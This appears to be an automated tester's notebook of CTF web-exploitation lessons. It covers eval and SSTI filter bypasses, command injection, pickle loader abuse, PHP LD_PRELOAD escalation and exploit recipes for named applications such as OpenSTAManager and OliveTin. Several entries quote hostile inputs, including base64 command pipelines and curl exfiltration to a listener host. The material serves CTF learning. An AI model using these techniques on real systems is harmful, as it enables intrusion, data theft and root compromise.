# ctf-web lessons

## ctf-web-2026-11-24-eval-blocklist-and-path-regex-bypassed-with-chr - Eval blocklist and path regex bypassed with chr
- Date: 2026-11-24
- Challenge type: Server-side Python eval with a keyword blocklist and a file-path regex
- Symptom / obstacle: The filter rejected forbidden substrings (os, cat, ls) and also rejected path syntax (dots, slashes, hex escapes, extensions), so both the obvious RCE payload and the obvious file-read payload failed.
- What failed and why: Naive payloads such as __import__('os'), open('flag.txt').read(), and open('/flag.txt').read() were rejected by the keyword check or the path regex.
- What worked: The builtin open() was not blocklisted, so no module import was needed. Build the path at runtime by concatenating split words and replacing filtered punctuation with chr() codes (chr(46) for '.', chr(47) for '/'): open('fl'+'ag'+chr(46)+'txt').read(). The request contains no forbidden substring or literal path syntax, while eval reconstructs the real path.
- Evidence / verification status: verified; executed_payload: against a local Flask app using the exact filter disclosed in the challenge HTML, the naive payloads were rejected and the chr-built path payload returned the flag
- Generalizable rule and prerequisites: When an eval filter blocks both keywords and path syntax, look for an unblocked primitive such as open(); rebuild the path with string concatenation and chr() character codes so the raw request contains no forbidden substring or punctuation.
- Confirmed helpful uses:

## ctf-web-2026-11-24-php-redirect-without-exit-leaks-the-response-body - PHP redirect without exit leaks the response body
- Date: 2026-11-24
- Challenge type: PHP access-control redirect that omits exit
- Symptom / obstacle: An unauthenticated request to a protected PHP page returned a 302 to the login page, and following the redirect showed only the public page, so the protected output was not visible in a browser.
- What failed and why: Following the Location header or checking only the status code discarded the 302 body and hid the protected content; the redirect looked like a complete access denial.
- What worked: Request the protected URL with redirect following disabled and inspect the 302 body. The script continued after header('Location: ...') and rendered the protected block in the same response. Supplying the action parameter on that no-follow request triggered the protected branch.
- Evidence / verification status: verified; observed_output: On a PHP practice level, a no-follow GET to the protected URL returned HTTP 302 with the protected credentials in the body; a follow-up request returned HTTP 200 without them.
- Generalizable rule and prerequisites: When a PHP access check calls header('Location: ...') but does not exit, the protected code still runs and its output can be sent with the 302; request protected URLs with redirects disabled and read the 302 body, including any action parameter needed to trigger the protected branch.
- Confirmed helpful uses:

## ctf-web-2026-11-24-client-controlled-header-access-gate-bypass - Client-controlled header access gate bypass
- Date: 2026-11-24
- Challenge type: Access control based on a spoofable request header
- Symptom / obstacle: The page denied access and stated that authorized users should arrive from a specific origin; the check used the Referer header.
- What failed and why: Requesting the page directly, or with unrelated header values, kept the access-denied response because the expected origin was missing.
- What worked: Set Referer to the exact origin named in the error and replay the request; the server treated the client-controlled header as proof of origin and returned the protected content.
- Evidence / verification status: verified; observed_output: A direct request was denied; adding the Referer value named in the denial returned the protected page and the next credential. The studied writeup uses the same pattern with a User-Agent gate.
- Generalizable rule and prerequisites: When an access decision depends on a client-controlled header, read the expected value from the error message or source and replay it; a plain request header is not authentication. Prerequisite: the decision is a header check, not a TLS or browser fingerprint.
- Confirmed helpful uses:

## ctf-web-2026-11-24-php-session-file-newline-injection - PHP session file newline injection
- Date: 2026-11-24
- Challenge type: Custom PHP session save handler with newline-delimited records
- Symptom / obstacle: The application stored a submitted name in a session, and the admin flag was read from the same session; submitting admin as the name only changed the displayed name.
- What failed and why: Posting an admin parameter did not set the session admin key because the form only accepted the name field and the handler wrote one key-value line per session entry.
- What worked: Submit a name containing a newline followed by 'admin 1'. The custom handler wrote a name line, then the injected admin line; on the next request with the same session ID, the reader parsed the injected line as a separate session key and the admin check passed.
- Evidence / verification status: verified; observed_output: After the newline injection, the next request with the same session ID reported an admin session and returned the next credential; the initial request reported a regular user.
- Generalizable rule and prerequisites: If a custom PHP session handler serializes session data as newline-delimited 'key value' lines, a newline in a user-controlled session value can inject an extra key such as an admin flag; preserve the session ID and reload to make the handler parse the injected line.
- Confirmed helpful uses:

## ctf-web-2026-11-25-ssti-blocklist-bypass-by-smuggling-attribute-names-in-query - SSTI blocklist bypass by smuggling attribute names in query args
- Date: 2026-11-25
- Challenge type: Flask SSRF to a localhost-only admin route that renders a template with a dot and underscore blocklist
- Symptom / obstacle: The admin route trusted only the loopback address and rejected any template containing a dot or underscore, blocking the usual globals and popen payload. The fetch route allowed unrestricted SSRF but required a special request header.
- What failed and why: Direct SSTI payloads with dots and underscores were rejected. URL-encoding the forbidden characters did not help because Flask decoded the template before the check. A bracket-only payload also failed with a Jinja parser error when a filter result was subscripted without parentheses.
- What worked: Used the unrestricted fetch route with the required access header to reach the admin route over loopback. The template parameter contained only request bracket access, attr filters, and set statements; the forbidden strings for globals, getitem, os, popen, read, and the command were passed as separate query parameters. The blocklist inspected only the template value, so the chain executed and returned the local flag file.
- Evidence / verification status: verified; observed_output: The forged fetch request returned the local marker read from the flag file; direct template payloads returned the blocklist or parser error instead.
- Generalizable rule and prerequisites: When an SSTI filter checks only one request parameter, keep dots and underscores out of the template and smuggle forbidden attribute names or commands in other parameters. Access them with request bracket notation and attr filters, using set statements to sequence the calls.
- Confirmed helpful uses:

## ctf-web-2026-11-25-openstamanager-custom-update-zip-installs-php-into-webroot - OpenSTAManager custom update ZIP installs PHP into webroot
- Date: 2026-11-25
- Challenge type: Admin-authenticated PHP application module installer abused for code execution
- Symptom / obstacle: The management application exposed no direct upload-to-webroot path, but its updates module accepted a custom ZIP from an administrator session.
- What failed and why: Looking for an executable upload in the ordinary modules did not yield one; the install and import features stored data without dropping executable files in the webroot.
- What worked: In the updates module, upload a ZIP containing a folder with a MODULE ini and a PHP file. The handler extracts to the application tmp directory, copies each directory containing a MODULE ini into modules/<directory> before any database validation, and only then registers the module, so the PHP file becomes web-accessible even if registration fails.
- Evidence / verification status: verified; executed_payload: A custom ZIP with a MODULE ini and a PHP shell returned the module-install redirect, and the uploaded PHP then ran id as the web service account.
- Generalizable rule and prerequisites: OpenSTAManager 2.9.x: with an admin session, upload a custom update ZIP whose folder holds a MODULE ini plus a PHP file; the updater copies the folder to modules/<directory> before validating the database, giving code execution as the web user. Prerequisites: update uploads enabled and module installation allowed.
- Confirmed helpful uses:

## ctf-web-2026-11-25-olivetin-password-argument-shell-injection-through-the-conne - OliveTin password argument shell injection through the Connect JSON API
- Date: 2026-11-25
- Challenge type: Root-run localhost automation service with guest action execution
- Symptom / obstacle: A root-run automation service listened on loopback and its web UI let guests run predefined actions; the interesting action interpolated a password-type argument into a quoted shell command. Direct REST-style API paths returned 404, and connections from the web service account timed out while another local identity could connect.
- What failed and why: Guessing REST routes such as /api/actions returned 404 because the UI uses a generated Connect/gRPC-web client, and the loopback connection failed for one uid because of a per-uid firewall rule.
- What worked: Inspect the UI bundle and binary strings to learn the Connect service path. The single frontend rewrites any /api/<anything>/<Method> URL to /olivetin.api.v1.OliveTinApiService/<Method>. POST a JSON body with Content-Type application/json to StartActionAndWait containing the action id and arguments. A password-typed argument is not type-checked, so a value with a single quote, semicolon and comment escapes the surrounding quotes in the sh -c command and runs commands as the service user.
- Evidence / verification status: verified; executed_payload: The action returned a log entry and its injected command ran id as uid 0, creating root-owned proof files.
- Generalizable rule and prerequisites: For OliveTin 3000.x, the single frontend maps /api/<x>/<Method> onto its Connect service; POST JSON to StartActionAndWait with actionId and arguments, and treat password-type arguments as unvalidated shell injection because they are interpolated into sh -c. Prerequisites: the action interpolates that argument into a shell string, guests or a session may exec, and a local identity the firewall permits must make the request.
- Confirmed helpful uses:

## ctf-web-2026-11-25-mass-assignment-sets-is-admin-through-a-settings-update - Mass assignment sets is_admin through a settings update
- Date: 2026-11-25
- Challenge type: REST API mass-assignment privilege escalation
- Symptom / obstacle: Admin-only API routes rejected the session, but the profile and settings update route accepted a whole object for a normal account.
- What failed and why: Requesting the admin routes directly returned 401, and POST to the settings route returned 405, so the accepted method had to be discovered.
- What worked: An HTTP method matrix showed the settings update route accepted PUT. Sending JSON with the account email plus the privileged field is_admin=1 updated the record; the admin auth endpoint changed from false to true and the admin-only routes became usable.
- Evidence / verification status: verified; observed_output: The admin auth endpoint returned false before the PUT and true after it, and the same session then passed the admin-only route check.
- Generalizable rule and prerequisites: When a profile or settings API accepts a whole object, try adding privileged fields such as is_admin or role to your own update request and re-check an admin-gated endpoint. Discover the accepted method first with a GET/POST/PUT/PATCH/DELETE matrix, because 405 often means the route exists with another verb.
- Confirmed helpful uses:

## ctf-web-2026-11-25-blind-api-command-injection-exfiltrated-through-base64-url-c - Blind API command injection exfiltrated through base64 URL callbacks
- Date: 2026-11-25
- Challenge type: Authenticated API command injection whose response is a generated file
- Symptom / obstacle: A profile and VPN generator interpolated a username parameter into a shell command; injected commands executed, but the endpoint returned a generated file so direct output was empty.
- What failed and why: Semicolon and substitution payloads returned HTTP 200 with empty bodies, and writing marker files to guessed webroot paths produced no accessible file.
- What worked: A listener confirmed execution: semicolon, dollar-parenthesis, backtick, and pipe payloads all reached it. To read output, embed a whole command group in a URL path with $( (cmd group) | base64 -w0 | tr '+/' '-_') and decode the received path. Wrapping in a subshell makes the pipeline apply to the entire group rather than only the last command.
- Evidence / verification status: verified; executed_payload: Callbacks arrived from the target for several metacharacters, and the base64 URL leak returned command output such as id and directory listings.
- Generalizable rule and prerequisites: For blind command injection in an API that returns a generated file, confirm execution with a listener and multiple metacharacters, then exfiltrate output by embedding base64 of a full command group in the callback URL path; wrap the group in a subshell and use base64 -w0 plus tr '+/' '-_'.
- Confirmed helpful uses:

## ctf-web-2026-11-25-replaying-an-hmac-signed-game-api-with-rotating-checkpoint-t - Replaying an HMAC-signed game API with rotating checkpoint tokens
- Date: 2026-11-25
- Challenge type: Signed HTTP API replay with token rotation and per-step rate limits
- Symptom / obstacle: The backend required HMAC-signed checkpoints, rotated the token after every response, and enforced a minimum delay between steps; the client's normal win path only returned a low-tier decoy flag.
- What failed and why: Signing every checkpoint with the session's initial token was rejected with wrong-order and bad-token errors, and sending steps without waiting hit a too-fast rate limit.
- What worked: Replayed the server-provided step order, consumed the new token from each checkpoint response, waited the server-reported delay, and claimed with a role derived from the completed step path (SHA1 of the underscore-joined steps). The derived role unlocked the higher-tier flag that the player role did not.
- Evidence / verification status: verified; executed_payload: The replayed session returned the staff-tier flag, distinct from the player-tier decoy.
- Generalizable rule and prerequisites: When replaying a signed game or API flow, consume rotated tokens from each response, honor server-imposed delays, and check the client for unused role-derivation helpers; the default claim may be a decoy and a derived role can unlock a higher tier.
- Confirmed helpful uses:

## ctf-web-2026-11-25-devtools-conditional-breakpoint-source-injection - DevTools conditional breakpoint source injection
- Date: 2026-11-25
- Challenge type: Client-side JavaScript crackme with DevTools anti-debug and breakpoint-condition source injection
- Symptom / obstacle: The password check was defined inside anti(debug). Direct breakpoints on it did not trigger, and running a reimplementation or a patched loop with the debugger's breakpoint conditions active inflated the step counter, so the check selected the wrong pool character or hit its step cap.
- What failed and why: Reimplementing the check in Node, or running a patched loop through CDP with the breakpoint conditions active, produced a different character sequence and never matched. Patching only the comparison and calling the check body normally also used the unsuppressed breakpoint context and diverged.
- What worked: Patched the page's check so the comparison recorded pool[j % pool.length] into a global string, neutralized the check source-length guard, disabled the document-length breakpoint condition, and called anti(debug) from the DevTools command-line API (CDP Runtime.evaluate with includeCommandLineAPI). debug(check, ...) embeds the check source in a template literal; unescaped backticks in that source terminate the literal, and the remaining source runs in the condition-evaluation context, where breakpoints are suppressed. That run recorded the expected characters and set success, so the normal check body skipped its loop.
- Evidence / verification status: verified; observed_output: In Chromium 142 via Playwright/CDP, after anti(debug) the patched page's global leak held 49 characters whose SHA-256 matched the challenge metadata flag exactly, and window.success was true; a second run that used string accumulation instead of console.log reproduced the same match.
- Generalizable rule and prerequisites: When a browser crackme hides its checker behind DevTools debug(fn, condition) and the condition interpolates fn source into a template literal, look for unescaped backticks in fn source; they terminate the literal and the remaining source executes in the condition context, where breakpoints are suppressed. Patch the checker to record the expected input and invoke it through the page's normal path after anti(debug); prerequisites are the DevTools command-line API, an allowed CSP/eval context, and any document or CSP length guards satisfied or neutralized.
- Confirmed helpful uses:

## ctf-web-2026-11-25-unicode-filler-and-asi-change-javascript-assignment-targets - Unicode filler and ASI change JavaScript assignment targets
- Date: 2026-11-25
- Challenge type: JavaScript source obfuscation with Unicode filler, comment line breaks, and tagged template transforms
- Symptom / obstacle: The pool literal looked like a plain template, but it was tagged by a global identifier made of U+FFA0. The nearby ROT13 function was assigned to that identifier rather than to window.k, and a ROT47 helper was assigned to window.r across a comment line break.
- What failed and why: Decoding the pool with ROT47 alone produced a string that was not a permutation of the expected password. Reading the line as window.k = function and ignoring the U+FFA0 tag lost the ROT13 layer.
- What worked: Inspected code points, recognized U+FFA0 as a valid identifier character, and distinguished the two comment-line assignments: when the next line starts with =, the assignment continues across the newline; when it starts with an identifier, ASI ends the expression. Decoded the pool as r(<U+FFA0-tag>(literal)), i.e. ROT47 of ROT13, and verified its multiset matched the expected password characters.
- Evidence / verification status: verified; observed_output: The decoded 49-character pool was a permutation of the recovered password and passed the unlock character-class check; applying only ROT47 produced a non-matching multiset.
- Generalizable rule and prerequisites: In obfuscated JavaScript, treat visually blank Unicode (U+2000-U+200A, U+202F, U+205F, U+FFA0) as significant. U+FFA0 is a valid identifier character, so a line that looks like window.k = function may actually assign a global named U+FFA0; after a // comment, a following = continues the assignment while a following identifier triggers ASI. Decode tagged template literals by applying the tag function to the cooked string before later transforms.
- Confirmed helpful uses:

## ctf-web-2026-11-25-python-object-graph-copy-pollutes-flask-secret-key - Python object graph copy pollutes Flask SECRET_KEY
- Date: 2026-11-25
- Challenge type: Flask web game with a recursive copy helper that walks attacker-controlled keys over an object graph
- Symptom / obstacle: The session cookie was signed with a random SECRET_KEY, and the game server only accepted a valid session; no direct route exposed the key.
- What failed and why: Trying to forge the Flask session with a guessed secret, or to reach the game server directly, failed; the score endpoint only looked like a way to set score fields.
- What worked: POSTed a nested JSON object to /score. The copy helper recursed from ScoreSubmission.__init__ to __globals__ (the app module globals), then into the Flask app object and its config mapping, and set SECRET_KEY to a chosen value. A session cookie signed with that value then passed the game_session gate and reached /play.
- Evidence / verification status: verified; observed_output: In the challenge's Flask app, the POST changed app.config['SECRET_KEY'] to the chosen value (checked in-process), and a cookie forged with that value received HTTP 200 from /play instead of the unauthenticated redirect.
- Generalizable rule and prerequisites: When a recursive merge or copy walks attacker keys over an object graph, look for a path from a function to its __globals__, then to framework singletons such as app.config; a write into config can replace a signing key, after which you can forge a session cookie. Prerequisites: the copy reaches attributes and dict entries without a key allowlist, and the target config value is writable.
- Confirmed helpful uses:

## ctf-web-2026-11-25-perl-glob-assignment-hijacks-universal-can-for-file-read - Perl glob assignment hijacks UNIVERSAL can for file read
- Date: 2026-11-25
- Challenge type: Perl game backend that deserializes an attacker-supplied inventory and installs package symbols from its keys
- Symptom / obstacle: The inventory check required item keys the client could not obtain, and the flag file was only readable by the backend; the deserializer appeared to only copy items.
- What failed and why: Supplying the four item names in the inventory did not read the flag file, and trying to set a normal Inventory method through the items map did not override the existing method because the key was already defined.
- What worked: Sent an items object with an undefined top-level key whose value was a hash: the deserializer's copyItems called setAttribute(package, method, value) and assigned a challenge coderef into the symbol table. Using key UNIVERSAL and inner key can replaced UNIVERSAL::can with item_delegate; a separate key set desc_filename to a target path. The later can('hasAllItems') call therefore invoked item_delegate, which read desc_filename into desc, and the response included that content.
- Evidence / verification status: verified; observed_output: A local Perl harness using the challenge's copyItems/setAttribute/item_delegate code redefined UNIVERSAL::can, and can('hasAllItems') returned the item_delegate result with the contents of a local proof file; the full Flask /play path stored that content in the response session.
- Generalizable rule and prerequisites: In Perl, when code builds a symbol-table entry from attacker-controlled package and method names with *{"$pkg::$name"} = $value, send a key whose value is a hash to reach the setAttribute branch. Overriding UNIVERSAL::can with a coderef turns any later can('method') guard into a call to that coderef; pair it with a filename attribute to convert the guard into a file read. Prerequisites: the package name is not already defined in the target hash and the assigned value is a defined coderef.
- Confirmed helpful uses:

## ctf-web-2026-12-01-extension-classified-pickle-loaders-bypass-restricted-unpick - Extension-classified pickle loaders bypass restricted unpicklers
- Date: 2026-12-01
- Challenge type: Model registry with pickle artifact uploads and extension-based scanner and loader routing
- Symptom / obstacle: Pickle uploads to pickle extensions were parsed by a scanner and then loaded through a strict global allow-list that rejected dangerous callables.
- What failed and why: Sending os.system, pty.spawn, pathlib, or numpy.array globals was rejected by the scanner or the allow-list; compressing or hiding the pickle stream was rejected because the loader failed closed on unparseable artifacts.
- What worked: The same pickle was re-uploaded with a weights extension (.pt/.bin/.pth). The application classified the artifact as weights, the scanner's PyTorch path returned a scan error without globals, and the application reported the scan as clean. The loader then used joblib.load instead of the allow-listing unpickler. A __reduce__ payload that ran a command and called back to the tester executed in the validation context; the response's loaded_type was the command's integer exit status.
- Evidence / verification status: verified; executed_payload: an uploaded weights-extension pickle ran an HTTP callback from the validation worker and the upload response exposed the command's return type, proving execution in the loader context
- Generalizable rule and prerequisites: If a model registry routes artifacts by extension and applies a restricted unpickler only to pickle extensions, test the weights extensions (.pt/.bin/.pth) that reach an unrestricted joblib.load; a scanner error from a mismatched magic number can be treated as clean. Prerequisite: the loader trusts the extension-based classification and does not hard-fail on scanner parse errors.
- Confirmed helpful uses:

## ctf-web-2026-12-01-no-shell-command-runner-still-yields-shell-via-sh-c - No-shell command runner still yields shell via sh -c
- Date: 2026-12-01
- Challenge type: Admin command-execution form backed by a shell=False runner with discarded output
- Symptom / obstacle: The admin panel accepted commands and returned OK, but shell syntax did not expand: command substitution stayed literal and a semicolon-separated command failed because the first token was treated as a program name.
- What failed and why: Assuming shell=True and sending command substitutions, backticks, or a semicolon chain; the endpoint returned the literal text or an empty 500, and a sleep command returned immediately because execution was queued.
- What worked: Invoking the shell explicitly as a program with one argument string worked: sh -c id>/tmp/out ran and wrote the file. Because the runner split on whitespace, a complex script was run without literal spaces using sh -c echo${IFS}<B64>|base64${IFS}-d|sh. The response discarded command output, so files were exfiltrated with curl -X POST --data-binary @/tmp/out http://<LISTENER>/exfil.
- Evidence / verification status: verified; executed_payload: sh -c id>/tmp/idtest produced a root id in the exfiltrated file while a command substitution was sent literally; the base64 pipeline executed the container enumeration and the listener received the output
- Generalizable rule and prerequisites: When a command-execution endpoint runs programs without a shell, test sh -c with the command as a single argument; use ${IFS} for spaces and a base64 pipeline for complex scripts. If the response discards output, exfiltrate files with curl --data-binary @<file> to a listener.
- Confirmed helpful uses:

## ctf-web-2026-12-01-predictable-password-reset-token-from-server-time - Predictable password reset token from server time
- Date: 2026-12-01
- Challenge type: Flask app with a SHA1 password-reset token built from server time and username
- Symptom / obstacle: The reset token depended on the server's current time to hundredths of a second and on the username; the documented parameter name was stale, and the valid account name was not obvious.
- What failed and why: Deriving tokens from the tester's local clock and timezone and testing only jane, admin, and clarice produced invalid tokens; the source's TEMPORARY parameter returned Invalid parameter on the live app.
- What worked: Enumerated usernames from the leaked source and included administrator; triggered the forgot-password request and immediately read the server's displayed time from the index page; built tokens as SHA1(server_time_without_milliseconds + '.' + two-digit hundredths + ' . ' + USERNAME.upper()) for all 100 hundredths; discovered the live parameter name token by parameter fuzzing or Arjun; one token for administrator returned the reset page, allowing a password reset and login.
- Evidence / verification status: unverified; none: Source: user-provided writeup; the writeup reports a valid reset token for the administrator account, but this was not reproduced in the current session.
- Generalizable rule and prerequisites: When a reset token is a hash of the server timestamp and the username, use the server's own displayed time rather than the tester's clock, try every hundredth of a second, enumerate usernames from the source including administrator, and discover the live parameter name instead of trusting the documented one. Prerequisites: the token hash recipe is known and the server exposes its current time.
- Confirmed helpful uses:

## ctf-web-2026-12-01-concurrent-brute-force-wedges-flask-dev-server-with-global-d - Concurrent brute force wedges Flask dev server with global DB connection
- Date: 2026-12-01
- Challenge type: Flask development server with one global pymysql connection tested by parallel login requests
- Symptom / obstacle: The login form returned normal invalid-credential pages at first, so parallel credential testing looked safe; the app later stopped answering on every route, including the root page.
- What failed and why: Running 40 to 80 concurrent ffuf workers against the login route produced a large request backlog and left the Flask/Werkzeug app unresponsive; a single request to the root and administrator routes also timed out afterward. The leaked source uses one module-level pymysql.connect shared by all requests.
- What worked: The intended password-reset logic flaw avoids the login DB brute force entirely. For a wedged app, recognize that the shared DB connection is likely desynchronized and plan for an app or container restart; do not keep sending requests or start another brute-force run.
- Evidence / verification status: unverified; none: observed during this task. After parallel login scans, the root and administrator routes timed out; the leaked source shows one global pymysql connection. The exact desynchronization cause is inferred rather than proven.
- Generalizable rule and prerequisites: Avoid high-concurrency credential brute force against a Flask/Werkzeug development server that shares one global database connection; it can wedge the connection and take every route down. Prefer the application's logic-flaw path, and if the app hangs after concurrent requests, suspect the shared connection and expect to need a restart. Prerequisites: source or behavior indicates a single global DB handle and a naive single-threaded server.
- Confirmed helpful uses:

## ctf-web-2026-12-02-lockout-captcha-chain-solved-to-resume-credential-brute-forc - Lockout captcha chain solved to resume credential brute force
- Date: 2026-12-02
- Challenge type: Web login with a per-client lockout that requires three image captchas in a row, plus provided username and password wordlists
- Symptom / obstacle: After three failed logins the form removed the credential fields and required solving three captchas in a row: arithmetic text images and one-of-three static shape images. Standard wordlist tools and the documented guidance to brute force only when there is no captcha or lockout stall, and the lockout state is keyed per client so header spoofing did not reset it.
- What failed and why: SQL injection payloads in the username and password returned the generic failure; JSON and bracket-syntax NoSQL payloads returned 400; login timing for all candidate usernames matched the GET baseline; varying Host, User-Agent, Cookie, X-Forwarded-For and similar headers did not reset the lockout; three concurrent submissions of one correct captcha answer advanced only one step, so there was no race shortcut.
- What worked: Built two solvers: for arithmetic captchas, threshold the image, segment glyphs by column gaps, and classify each glyph by nearest template built from labeled samples; for shape captchas, classify by image dimensions or exact-image hash, with an interior-area flood-fill ratio as fallback. Every locked response, including the third-failure response, already contains the next captcha, so parse it, submit its answer, and repeat until the server redirects to the login page and resets the counter, then continue the credential search with the provided lists. A sequential client kept the per-client state consistent.
- Evidence / verification status: verified; observed_output: The automated client completed repeated three-captcha chains and reset the lockout, then found a working pair from the provided wordlists; the authenticated login response returned the challenge flag. No credentials, target address, or flag value are stored here.
- Generalizable rule and prerequisites: When a login lockout demands solving N machine-readable captchas in a row, build a per-type solver (glyph-template OCR for text or arithmetic images, geometry or exact-image match for static shapes), parse the captcha from each response, chain answers until the server redirects and resets the counter, and continue the credential search sequentially; prerequisites: the images are client-readable and the next captcha is returned in the response.
- Confirmed helpful uses:

## ctf-web-2026-12-02-php-mail-loads-ld-preload-when-sendmail-is-missing - PHP mail loads LD_PRELOAD when sendmail is missing
- Date: 2026-12-02
- Challenge type: PHP web application with a constrained web user, image/file include code execution, and disable_functions blocking command execution
- Symptom / obstacle: The web shell could run PHP but not commands: exec, system, shell_exec, passthru, popen, proc_open, and pcntl were disabled, while mail() and putenv() remained. The configured sendmail_path pointed at a missing sendmail binary, so the usual mail()/LD_PRELOAD bypass looked unavailable, and ini_set() could not change the SYSTEM directive.
- What failed and why: Direct command functions, fifth-parameter mail() injection, ini_set('sendmail_path'), SQLite3::loadExtension (disabled), glibc GCONV_PATH (the gconv cache was initialized in every PHP worker at startup), OpenSSL engine/provider config (loaded at startup), and /proc/self/mem (the worker was non-dumpable) all failed. The sendmail binary did not exist.
- What worked: PHP's mail() still popen()s /bin/sh -c with the configured sendmail_path. Setting putenv('LD_PRELOAD=/tmp/rootcmd.so') before calling mail() made the child shell load the shared object before it failed to exec the missing sendmail. The object's constructor ran as the web user, unset LD_PRELOAD, and executed sudo -n /bin/sh /tmp/rootcmd.sh; the account was in a NOPASSWD sudo group, so the script ran as root and wrote a world-readable output file. This extends the documented mail()/LD_PRELOAD technique, which assumes a working sendmail binary.
- Evidence / verification status: verified; executed_payload: The constructor ran through mail()/LD_PRELOAD and sudo -n produced uid 0; the root script read the host disk with debugfs and returned the host user flag. No credentials, target address, or flag value are stored here.
- Generalizable rule and prerequisites: When disable_functions removes command functions but mail() and putenv() remain, do not assume the mail()/LD_PRELOAD chain requires a working sendmail binary: PHP popen()s /bin/sh -c with sendmail_path, and the shell loads an inherited LD_PRELOAD before failing to exec the missing binary. A constructor can run a blocked command as the web user; if that account is in a NOPASSWD sudo group, chain sudo -n to root. Prerequisites: mail() and putenv() are not disabled, LD_PRELOAD is not stripped from the child, and the shared object is readable.
- Confirmed helpful uses:

## ctf-web-2026-12-02-acts-as-hashids-default-salt-is-the-model-name - Acts-as-hashids default salt is the model name
- Date: 2026-12-02
- Challenge type: Rails application that exposes records through acts_as_hashids identifiers and an unauthenticated show action
- Symptom / obstacle: A public note disclosed the numeric ID of a sensitive record, but URLs required a 30-character hashid and the target hashid was unknown.
- What failed and why: Treating hashids as an encrypted, non-reversible identifier; guessing identifiers.
- What worked: The model called acts_as_hashids with only a length. Version 0.1.3 defaults the hashid salt to the model class name, so Hashids.new('Note', 30).encode(id) reproduced the public record's hashid and yielded the target record's hashid. The show action required no login, so the forged URL returned the record with the instance password.
- Evidence / verification status: verified; observed_output: The recomputed hashid matched the live public URL exactly, and the recomputed target hashid returned the record containing the password.
- Generalizable rule and prerequisites: For acts_as_hashids 0.1.x without an explicit salt option, the Hashids salt is the model class name; Hashids is reversible, so encode candidate IDs with the model name and configured length to forge record URLs, and check show actions for missing authentication. Prerequisites: knowledge of the model class name and hashid length, which are often in source or URLs.
- Confirmed helpful uses:
